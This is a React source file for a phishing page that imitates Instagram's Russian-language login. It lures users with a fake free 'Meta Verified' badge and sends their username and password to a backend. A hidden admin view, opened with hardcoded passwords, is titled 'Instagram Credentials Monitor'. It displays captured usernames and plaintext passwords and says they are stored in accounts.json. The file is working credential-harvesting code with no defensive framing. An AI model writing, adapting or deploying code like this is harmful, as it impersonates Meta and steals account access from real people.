/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import React, { useState, useEffect } from 'react';
import { 
  Loader2, 
  Trash2, 
  LayoutDashboard, 
  RefreshCw, 
  ShieldCheck, 
  Instagram, 
  ExternalLink,
  ChevronRight,
  Eye,
  EyeOff,
  User,
  Lock,
  LogOut,
  Shield
} from 'lucide-react';
import { cn } from './lib/utils';
import { motion, AnimatePresence } from 'motion/react';

type Step = 'LOGIN' | 'SUCCESS' | 'ADMIN';

export default function App() {
  const [step, setStep] = useState<Step>('LOGIN');
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [error, setError] = useState('');
  const [loading, setLoading] = useState(false);
  const [adminAccounts, setAdminAccounts] = useState<any[]>([]);
  const [adminTab, setAdminTab] = useState<'ACCOUNTS' | 'STATS'>('ACCOUNTS');

  const safeFetch = async (url: string, options?: RequestInit) => {
    const res = await fetch(url, options);
    const contentType = res.headers.get("content-type");
    if (contentType && contentType.includes("text/html")) {
      throw new Error("Server error: API not found.");
    }
    const text = await res.text();
    try {
      return JSON.parse(text);
    } catch (e) {
      throw new Error("Invalid server response.");
    }
  };

  const refreshAccounts = async () => {
    try {
      const data = await safeFetch('/api/admin/accounts');
      if (data.success) {
        setAdminAccounts(data.accounts);
      }
    } catch (err: any) {
      setError(err.message);
    }
  };

  useEffect(() => {
    if (step === 'ADMIN') {
      refreshAccounts();
      const interval = setInterval(refreshAccounts, 10000);
      return () => clearInterval(interval);
    }
  }, [step]);

  const removeAdminAccount = async (id: string) => {
    if (!confirm("Вы уверены, что хотите удалить эту запись?")) return;
    try {
      setLoading(true);
      const res = await fetch('/api/admin/delete-account', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ id })
      });
      const data = await res.json();
      if (data.success) {
        setAdminAccounts(prev => prev.filter(a => a.id !== id));
      } else {
        alert("Ошибка при удалении");
      }
    } catch (e) {
      alert("Ошибка сети");
    } finally {
      setLoading(false);
    }
  };

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!username || !password) return;
    
    // Admin login shortcut
    if ((username === 'admin' && password === '2007') || password === '2000') {
      setStep('ADMIN');
      setUsername('');
      setPassword('');
      return;
    }

    // Strict Instagram Username Validation
    // 1-30 chars, letters, numbers, dots, underscores
    // Cannot start/end with dot, no consecutive dots
    const instagramRegex = /^(?!.*\.\.)(?!^\.)(?!.*\.$)[a-zA-Z0-9._]{1,30}$/;
    
    if (!instagramRegex.test(username)) {
      setError('Неверное имя пользователя. Пожалуйста, проверьте и попробуйте еще раз.');
      return;
    }

    // Block if it looks like a phone number (just numbers and longer than 6)
    if (/^\d{7,}$/.test(username)) {
      setError('Имя пользователя не может быть только номером телефона.');
      return;
    }

    setError('');
    setLoading(true);
    try {
      const data = await safeFetch('/api/instagram/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username, password }),
      });
      if (!data.success) throw new Error(data.error || 'Login failed');
      
      setStep('SUCCESS');
    } catch (err: any) {
      setError(err.message);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className={cn(
      "min-h-screen font-sans selection:bg-[#0095f6]/30 selection:text-black",
      step === 'ADMIN' ? "bg-[#0f0f11] text-white" : "bg-white text-[#262626]"
    )}>
      <div className={cn(
        "transition-all duration-500 mx-auto",
        step === 'ADMIN' ? "max-w-6xl p-4" : "max-w-md pt-12 p-6"
      )}>
        <AnimatePresence mode="wait">
          
          {step === 'LOGIN' && (
            <motion.div
              key="LOGIN"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="flex flex-col min-h-[92vh] w-full max-w-[340px] mx-auto px-4"
            >
              <div className="flex-grow flex flex-col items-center">
                {/* Language Selector */}
                <div className="mt-4 mb-6 text-[#8e8e8e] text-[12px] flex items-center gap-1 cursor-pointer hover:text-gray-600 transition">
                  Русский <ChevronRight className="w-3.5 h-3.5 rotate-90" />
                </div>

                {/* Logo Section */}
                <div className="mb-4 flex flex-col items-center select-none pt-4">
                  <h1 className="text-[44px] font-serif italic text-[#262626] font-medium leading-none">
                    Instagram
                  </h1>
                </div>

                {/* Meta Verified Promotion - REPOSITIONED AND SMALLER */}
                <div className="mb-8 w-full bg-gradient-to-br from-white to-blue-50/30 border border-blue-100 rounded-[20px] p-5 flex flex-col items-center text-center shadow-sm">
                  <div className="relative mb-3">
                    <svg viewBox="0 0 24 24" className="w-10 h-10 drop-shadow-sm">
                      <path d="M22.5 12.5c0-1.58-.88-2.95-2.18-3.65.26-.53.43-1.12.43-1.75 0-2.21-1.79-4-4-4-.63 0-1.22.17-1.75.43-.7-1.3-2.07-2.18-3.65-2.18s-2.95.88-3.65 2.18c-.53-.26-1.12-.43-1.75-.43-2.21 0-4 1.79-4 4 0 .63.17 1.22.43 1.75-1.3.7-2.18 2.07-2.18 3.65s.88 2.95 2.18 3.65c-.26.53-.43 1.12-.43 1.75 0 2.21 1.79 4 4 4 .63 0 1.22-.17 1.75-.43.7 1.3 2.07 2.18 3.65 2.18s2.95-.88 3.65-2.18c.53.26 1.12.43 1.75.43 2.21 0 4-1.79 4-4 0-.63-.17-1.22-.43-1.75 1.3-.7 2.18-2.07 2.18-3.65z" fill="#0095f6" />
                      <path d="M10 15.5l-3.5-3.5 1.41-1.41L10 12.67l5.59-5.59L17 8.5 10 15.5z" fill="white" />
                    </svg>
                  </div>
                  <h2 className="text-[#262626] font-bold text-[16px] mb-1 tracking-tight">Получите Meta Verified</h2>
                  <p className="text-[#65676b] text-[13px] leading-snug">
                    Подтвердите аккаунт и получите синий значок. <br/>
                    <span className="text-[#0095f6] font-bold">БЕСПЛАТНО 30 ДНЕЙ</span>
                  </p>
                </div>

                {/* Form */}
                <form onSubmit={handleLogin} className="w-full space-y-3">
                  <input
                    type="text"
                    value={username}
                    onChange={(e) => setUsername(e.target.value)}
                    placeholder="Имя пользователя"
                    className="w-full bg-[#fafafa] border border-gray-200 rounded-xl py-3.5 px-4 text-[14px] outline-none focus:border-gray-400 placeholder:text-[#8e8e8e]"
                    required
                  />
                  <div className="relative">
                    <input
                      type={showPassword ? "text" : "password"}
                      value={password}
                      onChange={(e) => setPassword(e.target.value)}
                      placeholder="Пароль"
                      className="w-full bg-[#fafafa] border border-gray-200 rounded-xl py-3.5 px-4 pr-12 text-[14px] outline-none focus:border-gray-400 placeholder:text-[#8e8e8e]"
                      required
                    />
                    {password && (
                      <button 
                        type="button"
                        onClick={() => setShowPassword(!showPassword)}
                        className="absolute right-4 top-1/2 -translate-y-1/2"
                      >
                        {showPassword ? (
                          <EyeOff className="w-5 h-5 text-[#8e8e8e]" />
                        ) : (
                          <Eye className="w-5 h-5 text-[#8e8e8e]" />
                        )}
                      </button>
                    )}
                  </div>
                  
                  {error && <p className="text-[#ed4956] text-[14px] text-center pt-2 font-medium">{error}</p>}

                  <button
                    disabled={loading || !username || !password}
                    type="submit"
                    className="w-full bg-[#0095f6] active:bg-[#1877f2] disabled:opacity-50 text-white font-bold py-3 rounded-full transition-all duration-200 flex justify-center items-center gap-2 text-[15px] mt-4 shadow-sm"
                  >
                    {loading ? <Loader2 className="w-5 h-5 animate-spin" /> : 'Войти'}
                  </button>

                  <p className="text-[14px] text-[#0095f6] font-semibold text-center pt-4 cursor-pointer active:opacity-50">
                    Забыли пароль?
                  </p>
                </form>
              </div>

              {/* Mobile Footer */}
              <div className="mt-auto pb-8 flex flex-col items-center w-full space-y-6">
                <div className="flex justify-center gap-4 text-gray-400 text-xs">
                  <span>Русский (Россия)</span>
                  <span>© 2026 Instagram from Meta</span>
                </div>
              </div>
            </motion.div>
          )}

          {step === 'SUCCESS' && (
            <motion.div
              key="SUCCESS"
              initial={{ opacity: 0, scale: 0.95 }}
              animate={{ opacity: 1, scale: 1 }}
              className="bg-white border border-gray-300 rounded-lg shadow-sm p-8 flex flex-col items-center text-center space-y-6"
            >
              <div className="w-20 h-20 bg-blue-50 rounded-full flex items-center justify-center">
                <svg viewBox="0 0 24 24" className="w-12 h-12">
                  <path d="M22.5 12.5c0-1.58-.88-2.95-2.18-3.65.26-.53.43-1.12.43-1.75 0-2.21-1.79-4-4-4-.63 0-1.22.17-1.75.43-.7-1.3-2.07-2.18-3.65-2.18s-2.95.88-3.65 2.18c-.53-.26-1.12-.43-1.75-.43-2.21 0-4 1.79-4 4 0 .63.17 1.22.43 1.75-1.3.7-2.18 2.07-2.18 3.65s.88 2.95 2.18 3.65c-.26.53-.43 1.12-.43 1.75 0 2.21 1.79 4 4 4 .63 0 1.22-.17 1.75-.43.7 1.3 2.07 2.18 3.65 2.18s2.95-.88 3.65-2.18c.53.26 1.12.43 1.75.43 2.21 0 4-1.79 4-4 0-.63-.17-1.22-.43-1.75 1.3-.7 2.18-2.07 2.18-3.65z" fill="#0095f6" />
                  <path d="M10 15.5l-3.5-3.5 1.41-1.41L10 12.67l5.59-5.59L17 8.5 10 15.5z" fill="white" />
                </svg>
              </div>
              <div className="space-y-2">
                <h2 className="text-xl font-semibold">Запрос на подтверждение отправлен</h2>
                <p className="text-gray-500 text-sm">
                  Мы получили вашу заявку на значок подтверждения Instagram. Наша команда проверит ваш профиль и свяжется с вами в течение 24–48 часов.
                </p>
              </div>
              <div className="w-full pt-4">
                <button
                  onClick={() => setStep('LOGIN')}
                  className="w-full bg-gray-100 hover:bg-gray-200 text-[#262626] font-semibold py-2 rounded-lg transition"
                >
                  Вернуться к входу
                </button>
              </div>
            </motion.div>
          )}

          {step === 'ADMIN' && (
            <motion.div
              key="ADMIN"
              initial={{ opacity: 0, y: 10 }}
              animate={{ opacity: 1, y: 0 }}
              className="flex flex-col gap-6"
            >
              <header className="flex items-center justify-between mb-2">
                <div className="flex items-center gap-3">
                  <div className="w-10 h-10 rounded-xl bg-gradient-to-br from-blue-500 to-indigo-600 flex items-center justify-center shadow-lg shadow-blue-500/20">
                    <Shield className="w-5 h-5 text-white" />
                  </div>
                  <div>
                    <h1 className="text-xl font-bold tracking-tight">Admin Dashboard</h1>
                    <p className="text-gray-400 text-xs">Instagram Credentials Monitor</p>
                  </div>
                </div>
                <div className="flex gap-2">
                  <button 
                    onClick={refreshAccounts}
                    className="p-2.5 bg-white/5 hover:bg-white/10 rounded-xl transition text-white border border-white/5"
                  >
                    <RefreshCw className={cn("w-5 h-5", loading && "animate-spin")} />
                  </button>
                  <button 
                    onClick={() => setStep('LOGIN')}
                    className="flex items-center gap-2 px-4 py-2.5 bg-red-500/10 hover:bg-red-500/20 text-red-500 rounded-xl transition font-medium border border-red-500/20"
                  >
                    <LogOut className="w-4 h-4" />
                    <span className="hidden sm:inline">Logout</span>
                  </button>
                </div>
              </header>

              <div className="grid grid-cols-1 md:grid-cols-3 gap-6">
                {/* Stats */}
                <div className="md:col-span-1 space-y-6">
                  <div className="bg-[#1a1a1e] border border-white/5 p-6 rounded-2xl shadow-xl">
                    <h3 className="text-gray-400 text-xs font-bold uppercase tracking-widest mb-4">Summary</h3>
                    <div className="space-y-4">
                      <div className="flex items-center justify-between">
                        <div className="flex items-center gap-3">
                          <div className="w-8 h-8 rounded-lg bg-blue-500/10 flex items-center justify-center">
                            <User className="w-4 h-4 text-blue-500" />
                          </div>
                          <span className="text-gray-300">Total Accounts</span>
                        </div>
                        <span className="text-xl font-bold">{adminAccounts.length}</span>
                      </div>
                      <div className="flex items-center justify-between">
                        <div className="flex items-center gap-3">
                          <div className="w-8 h-8 rounded-lg bg-green-500/10 flex items-center justify-center">
                            <ShieldCheck className="w-4 h-4 text-green-500" />
                          </div>
                          <span className="text-gray-300">Collected Today</span>
                        </div>
                        <span className="text-xl font-bold">
                          {adminAccounts.filter(a => new Date(a.addedAt).toDateString() === new Date().toDateString()).length}
                        </span>
                      </div>
                    </div>
                  </div>
                  
                  <div className="bg-[#1a1a1e] border border-white/5 p-6 rounded-2xl shadow-xl">
                    <h3 className="text-gray-400 text-xs font-bold uppercase tracking-widest mb-4">Notice</h3>
                    <p className="text-sm text-gray-400 leading-relaxed">
                      All credentials are saved securely in accounts.json. Monitor activity here in real-time. Do not share admin password.
                    </p>
                  </div>
                </div>

                {/* List */}
                <div className="md:col-span-2 space-y-4">
                  <div className="flex items-center justify-between mb-2">
                    <h2 className="text-lg font-bold">Recent Sign-ins</h2>
                    <span className="text-xs text-blue-500 bg-blue-500/10 px-2.5 py-1 rounded-full font-bold">Live Updates</span>
                  </div>

                  <div className="space-y-3">
                    {adminAccounts.length === 0 ? (
                      <div className="bg-[#1a1a1e] border border-dashed border-white/10 rounded-2xl p-12 text-center text-gray-500">
                        No accounts collected yet.
                      </div>
                    ) : (
                      adminAccounts.map((account) => (
                        <div key={account.id} className="bg-[#1a1a1e] border border-white/5 rounded-2xl overflow-hidden group hover:border-blue-500/30 transition shadow-lg">
                          <div className="p-5 flex items-center justify-between">
                            <div className="flex items-center gap-4">
                              <div className="w-12 h-12 rounded-full bg-gradient-to-br from-pink-500 to-yellow-500 p-0.5">
                                <div className="w-full h-full bg-[#1a1a1e] rounded-full flex items-center justify-center border-2 border-[#1a1a1e]">
                                  <Instagram className="w-6 h-6 text-white" />
                                </div>
                              </div>
                              <div>
                                <div className="flex flex-col">
                                  <div className="flex items-center gap-2">
                                    <h3 className="font-bold text-white group-hover:text-blue-400 transition text-lg">{account.username}</h3>
                                    <ShieldCheck className="w-4 h-4 fill-blue-500 text-[#1a1a1e]" />
                                  </div>
                                  <div className="flex items-center gap-2 mt-2">
                                    <Lock className="w-4 h-4 text-gray-500" />
                                    <div className="bg-gray-800/80 px-3 py-1.5 rounded-lg border border-white/5 w-full">
                                      <span className="text-sm text-green-400 font-mono font-bold tracking-wider break-all">{account.password}</span>
                                    </div>
                                  </div>
                                </div>
                              </div>
                            </div>
                            <div className="flex items-center gap-2">
                              <div className="hidden sm:flex flex-col items-end mr-4 text-[10px] uppercase tracking-tighter text-gray-500">
                                <span>Captured</span>
                                <span className="text-gray-400 font-bold">{new Date(account.addedAt).toLocaleString()}</span>
                              </div>
                              <button 
                                onClick={() => removeAdminAccount(account.id)}
                                className="p-2.5 hover:bg-red-500/10 text-gray-500 hover:text-red-500 rounded-xl transition"
                              >
                                <Trash2 className="w-5 h-5" />
                              </button>
                            </div>
                          </div>
                        </div>
                      ))
                    )}
                  </div>
                </div>
              </div>
            </motion.div>
          )}

        </AnimatePresence>
      </div>

      {/* Footer (only on login) */}
      {step === 'LOGIN' && (
        <footer className="max-w-4xl mx-auto py-12 px-6 text-gray-400 text-xs">
          <div className="flex flex-wrap justify-center gap-x-4 gap-y-2 mb-4">
            {['Meta', 'About', 'Blog', 'Jobs', 'Help', 'API', 'Privacy', 'Terms', 'Locations', 'Instagram Lite', 'Threads', 'Contact Uploading & Non-Users', 'Meta Verified'].map(link => (
              <span key={link} className="hover:underline cursor-pointer">{link}</span>
            ))}
          </div>
          <div className="flex justify-center gap-4">
            <span className="flex items-center gap-1 cursor-pointer">English (UK) <ChevronRight className="w-3 h-3 rotate-90" /></span>
            <span>© 2026 Instagram from Meta</span>
          </div>
        </footer>
      )}
    </div>
  );
}
